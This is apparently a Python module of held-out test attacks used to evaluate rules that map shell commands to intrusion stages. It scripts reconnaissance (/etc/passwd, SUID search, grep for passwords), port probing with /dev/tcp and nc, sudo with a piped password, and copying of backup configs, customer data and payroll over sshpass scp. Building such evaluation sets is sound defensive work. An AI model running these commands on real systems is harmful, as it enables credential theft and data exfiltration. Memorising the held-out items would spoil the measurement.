"""Held-out attacks, used only to measure the mapping rules.

They reach the same goals with other tools and habits than the development
attacks: pipes, relative paths, archives, loops, shell built-ins, copies over
SSH. Written before the rules for commands, connections and files existed.
"""

from __future__ import annotations

from collections.abc import Callable

from development import BACKUP, DEPLOY, INTERN
from session import ADDRESSES, Session

WEB = ADDRESSES["web-01"]
FILE = ADDRESSES["file-01"]


def survey(session: Session) -> None:
    """Profile the jump host with less common commands."""
    if not session.login(INTERN):
        return
    host = "host://jump-01"
    files = "file://jump-01"
    session.step("observe", f"{host}/users", "w")
    session.step("observe", f"{host}/system", "cat /etc/os-release")
    session.step("observe", f"{host}/storage", "df -h")
    session.step("observe", f"{host}/processes", "ps -ef | grep -v root")
    session.step("observe", f"{host}/environment", "printenv")
    session.step("enumerate", f"{host}/accounts", "cat /etc/passwd")
    session.step("enumerate", f"{host}/accounts", "cut -d: -f1 /etc/passwd")
    session.step("enumerate", f"{files}/", "find / -maxdepth 3 -perm -4000 -type f")
    session.step("enumerate", f"{files}/srv", "ls -R /srv")
    session.step("enumerate", f"{files}/home/intern/notes", "cd notes && ls -lh")
    session.step("enumerate", f"{files}/home/netadmin", "ls /home/netadmin")
    session.step(
        "collect", f"{files}/home/intern/notes/handover.txt", "grep -i password notes/handover.txt"
    )


def probe(session: Session) -> None:
    """Look at network services without a scanner."""
    if not session.login(INTERN):
        return
    session.step("inspect", "tcp://file-01:22", f"ssh-keyscan -T 2 {FILE}")
    session.step("inspect", "tcp://file-01:22", f"echo > /dev/tcp/{FILE}/22")
    session.step("inspect", "tcp://file-01:445", f"echo > /dev/tcp/{FILE}/445")
    session.step("inspect", "tcp://web-01:8080", f"curl -sI -m 3 {WEB}:8080")
    session.step("inspect", "tcp://web-01:22", f"timeout 2 nc {WEB} 22 < /dev/null")
    session.step(
        "inspect",
        "tcp://web-01:22",
        f"for h in {WEB} {FILE}; do nc -z -w 1 $h 22; done",
        ("inspect", "tcp://file-01:22"),
    )


def harvest(session: Session) -> None:
    """Collect credentials and data from the web server."""
    if not (session.login(INTERN) and session.login(DEPLOY)):
        return
    files = "file://web-01"
    backup = f"{files}/opt/backup/backup.conf"
    session.step("request_access", "sudo://root@web-01", "echo Dep1oy-web | sudo -S -l")
    session.step("enumerate", f"{files}/opt", "find /opt -type f -readable")
    session.step("collect", backup, "tar czf /tmp/b.tgz /opt/backup")
    session.step("collect", backup, "base64 /opt/backup/backup.conf")
    session.step("collect", backup, "while read -r l; do echo $l; done < /opt/backup/backup.conf")
    session.step(
        "collect",
        f"{files}/srv/data/site/customers.csv",
        "cd /srv/data && cp site/customers.csv /tmp/",
    )
    session.step(
        "collect", f"{files}/srv/data/site/orders.csv", "head -n 5 /srv/data/site/orders.csv"
    )
    session.step(
        "move",
        BACKUP.target,
        f"sshpass -p {BACKUP.password} scp -o StrictHostKeyChecking=no "
        f"svc_backup@{FILE}:/srv/data/payroll.csv /tmp/",
        ("collect", "file://file-01/srv/data/payroll.csv"),
    )


def vault(session: Session) -> None:
    """Work through the file server."""
    if not all(session.login(login) for login in (INTERN, DEPLOY, BACKUP)):
        return
    data = "file://file-01/srv/data"
    session.step("observe", "host://file-01/system", "uptime")
    session.step("enumerate", data, "du -a /srv/data")
    session.step("collect", f"{data}/payroll.csv", "wc -l /srv/data/payroll.csv")
    session.step("collect", f"{data}/payroll.csv", "awk -F, '{print $1}' /srv/data/payroll.csv")
    session.step("collect", f"{data}/contracts/2026.csv", "tail -n 2 /srv/data/contracts/2026.csv")
    session.step("collect", f"{data}/payroll.csv", "grep -r employee /srv/data --include=pay*")
    session.step("request_access", "su://hr@file-01", "echo guess | su -c id hr")


ATTACKS: dict[str, Callable[[Session], None]] = {
    "survey": survey,
    "probe": probe,
    "harvest": harvest,
    "vault": vault,
}
